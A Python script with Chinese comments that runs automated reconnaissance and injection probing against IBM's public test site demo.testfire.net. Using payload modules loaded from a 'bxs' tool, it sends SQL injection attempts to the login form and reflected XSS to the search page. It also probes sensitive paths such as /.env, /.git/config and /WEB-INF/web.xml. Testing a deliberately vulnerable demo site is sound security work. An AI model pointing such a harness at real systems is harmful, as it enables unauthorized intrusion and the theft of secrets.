"""真站攻击：用 bxs 产出的工具，打 demo.testfire.net。

流程：侦察 -> 参数提取（bxs 产出）-> 载荷生成（bxs 产出）-> 真打 -> 记录
只做被动/低强度探测，不破坏。
"""

from __future__ import annotations

import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
ROOT = Path(__file__).resolve().parent
JOB = ROOT / "jobs" / "t14-real"
OUT = ROOT.parent / "真站攻击"
OUT.mkdir(exist_ok=True)

TARGET = "http://demo.testfire.net"
UA = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0",
      "Accept": "text/html,application/xhtml+xml,*/*"}
LOG = []


def req(path, data=None, headers=None, timeout=25):
    url = TARGET + path
    h = dict(UA)
    if headers:
        h.update(headers)
    body = data.encode() if isinstance(data, str) else data
    r = urllib.request.Request(url, data=body, headers=h,
                               method="POST" if body else "GET")
    t0 = time.time()
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            txt = resp.read().decode("utf-8", "replace")
            return {"status": resp.status, "body": txt, "url": resp.url,
                    "ms": int((time.time() - t0) * 1000)}
    except urllib.error.HTTPError as e:
        return {"status": e.code, "body": e.read().decode("utf-8", "replace"),
                "url": url, "ms": int((time.time() - t0) * 1000)}
    except Exception as e:
        return {"status": -1, "body": str(e)[:120], "url": url,
                "ms": int((time.time() - t0) * 1000)}


def log(step, ok, ev=""):
    LOG.append({"step": step, "ok": ok, "evidence": ev})
    print(f"  {'PASS' if ok else 'FAIL':5} {step:34} {ev[:80]}")


def load_tools():
    """加载 bxs 产出的三个工具（或 fallback）。"""
    sys.path.insert(0, str(JOB / "base"))
    import importlib.util

    def load(name, fname):
        p = JOB / "base" / fname
        spec = importlib.util.spec_from_file_location(name, p)
        m = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(m)
        return m

    return load("params", "params.py"), load("probes", "probes.py"), load("payloads", "payloads.py")


def main():
    print("=" * 74)
    print(f"真站攻击: {TARGET}   (IBM Altoro Mutual, 公开测试站)")
    print("=" * 74)

    params_m, probes_m, payloads_m = load_tools()

    # ---------- ① 侦察 ----------
    home = req("/")
    log("① 首页可达", home["status"] == 200, f"{home['status']} {len(home['body'])}B {home['ms']}ms")

    server = ""
    login = req("/login.jsp")
    forms = re.findall(r'<form[^>]*action="([^"]*)"', login["body"], re.I)
    log("② 登录页 + 表单", login["status"] == 200 and len(forms) > 0,
        f"form={forms[:2]}")

    # ---------- ③ 用 bxs 工具提取参数 ----------
    names = params_m.extract(login["body"])
    log("③ 参数提取（bxs 工具）", len(names) >= 3, f"{names}")

    # ---------- ④ 用 bxs 工具生成探测 ----------
    pairs = [("/login.jsp", n) for n in names if n not in ("btnSubmit",)]
    probes = probes_m.build(pairs)
    log("④ 探测生成（bxs 工具）", len(probes) == len(pairs), f"{[p['param'] for p in probes]}")

    # ---------- ⑤ SQLi 探测 ----------
    sqli_pl = payloads_m.sqli()
    log("⑤ 载荷生成（bxs 工具）", len(sqli_pl) >= 3, f"{sqli_pl[:3]}")

    # 真打：登录接口（uid/passw）
    sqli_hits = []
    for pl in sqli_pl[:5]:
        r = req("/doLogin", data=urllib.parse.urlencode(
            {"uid": pl, "passw": "x", "btnSubmit": "Login"}), headers={
            "Content-Type": "application/x-www-form-urlencoded"})
        low = r["body"].lower()
        # SQL 错误特征
        hit = any(k in low for k in ("sql", "syntax", "exception", "ora-", "jdbc", "quoted"))
        if hit:
            sqli_hits.append((pl, r["body"][:80]))
    log("⑥ SQLi 探测（真打）", len(sqli_hits) > 0,
        f"{sqli_hits[0][0]!r} -> {sqli_hits[0][1]}" if sqli_hits else "无 SQL 错误特征")

    # ---------- ⑦ XSS 反射 ----------
    xss_pl = payloads_m.xss()
    xss_hits = []
    for pl in xss_pl[:4]:
        r = req("/search.jsp?query=" + urllib.parse.quote(pl))
        if pl in r["body"] or pl.replace('"', "&quot;") in r["body"]:
            xss_hits.append((pl, "reflected"))
    log("⑦ XSS 反射（真打）", len(xss_hits) > 0,
        f"{xss_hits[0][0]!r}" if xss_hits else "未反射")

    # ---------- ⑧ 敏感路径 ----------
    hits = {}
    for p in ("/robots.txt", "/sitemap.xml", "/status.txt", "/WEB-INF/web.xml",
              "/.git/config", "/.env", "/admin"):
        r = req(p, timeout=15)
        if r["status"] == 200 and len(r["body"]) > 30:
            hits[p] = len(r["body"])
    log("⑧ 敏感路径探测", len(hits) > 0, json.dumps(hits, ensure_ascii=False))

    # ---------- ⑨ 目录/参数注入面 ----------
    r1 = req("/search.jsp?query=test")
    log("⑨ 搜索接口存在", r1["status"] == 200, f"{r1['status']} {len(r1['body'])}B")

    # ---------- 报告 ----------
    ok = sum(1 for x in LOG if x["ok"])
    total = len(LOG)
    print("=" * 74)
    print(f"完成 {ok}/{total}")
    (OUT / "attack_log.json").write_text(json.dumps({
        "target": TARGET, "ts": int(time.time()),
        "steps": LOG, "ok": ok, "total": total,
        "detail": {"params": names, "sqli_hits": sqli_hits,
                   "xss_hits": xss_hits, "paths": hits},
    }, ensure_ascii=False, indent=1), encoding="utf-8")
    print(f"  -> {OUT / 'attack_log.json'}")


if __name__ == "__main__":
    main()
